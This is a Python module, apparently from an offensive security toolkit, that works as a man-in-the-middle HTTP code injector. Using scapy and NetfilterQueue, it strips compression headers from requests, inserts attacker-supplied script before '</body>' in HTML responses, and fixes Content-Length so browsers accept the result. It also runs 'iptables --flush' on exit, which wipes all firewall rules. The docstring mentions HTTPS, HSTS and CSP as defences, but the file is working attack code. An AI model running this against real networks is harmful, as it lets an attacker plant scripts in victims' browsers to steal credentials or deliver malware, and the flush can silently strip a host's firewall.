"""HTTP code injector.

While man-in-the-middle, rewrites HTTP responses to insert attacker code (for
example a ``<script>`` tag) just before ``</body>``, and fixes Content-Length
so the browser accepts it. Strips ``Accept-Encoding`` from requests so servers
reply in plain text we can edit.

Only works against clear-text HTTP — another concrete argument for HTTPS
everywhere. Defence: HTTPS + HSTS, and Subresource Integrity / CSP.
"""

from __future__ import annotations

import re
import subprocess

import scapy.all as scapy

from ..console import console
from ._nfqueue import require_nfqueue


def _set_load(scapy_packet, load: str):
    scapy_packet[scapy.Raw].load = load
    del scapy_packet[scapy.IP].len
    del scapy_packet[scapy.IP].chksum
    del scapy_packet[scapy.TCP].chksum
    return scapy_packet


def _build_handler(injection_code: str):
    def process(packet) -> None:
        scapy_packet = scapy.IP(packet.get_payload())
        try:
            if scapy_packet.haslayer(scapy.Raw):
                load = scapy_packet[scapy.Raw].load.decode()
                if scapy_packet[scapy.TCP].dport == 80:
                    # Request: ask the server not to compress, so we can edit it.
                    load = re.sub("Accept-Encoding:.*?\\r\\n", "", load)
                elif scapy_packet[scapy.TCP].sport == 80:
                    # Response: inject before </body> and fix Content-Length.
                    load = load.replace("</body>", injection_code + "</body>")
                    m = re.search(r"(?:Content-Length:\s)(\d*)", load)
                    if m and "text/html" in load:
                        original = m.group(1)
                        updated = int(original) + len(injection_code)
                        load = load.replace(original, str(updated))

                if load != scapy_packet[scapy.Raw].load.decode(errors="replace"):
                    packet.set_payload(bytes(_set_load(scapy_packet, load)))
        except (UnicodeDecodeError, IndexError):
            pass
        packet.accept()

    return process


def run(injection_code: str, chain: str = "FORWARD", queue_num: int = 0) -> None:
    """Inject *injection_code* into HTTP responses passing through *chain*."""
    NetfilterQueue = require_nfqueue()
    subprocess.call(f"iptables -I {chain.upper()} -j NFQUEUE --queue-num {queue_num}", shell=True)
    console.print(f"[info]Injecting into HTTP responses on {chain.upper()} — Ctrl+C to stop.[/info]")
    queue = NetfilterQueue()
    queue.bind(queue_num, _build_handler(injection_code))
    try:
        queue.run()
    except KeyboardInterrupt:
        console.print("\n[warn]Stopping — flushing iptables...[/warn]")
    finally:
        subprocess.call("iptables --flush", shell=True)
        console.print("[ok]iptables flushed. Code injection stopped.[/ok]")
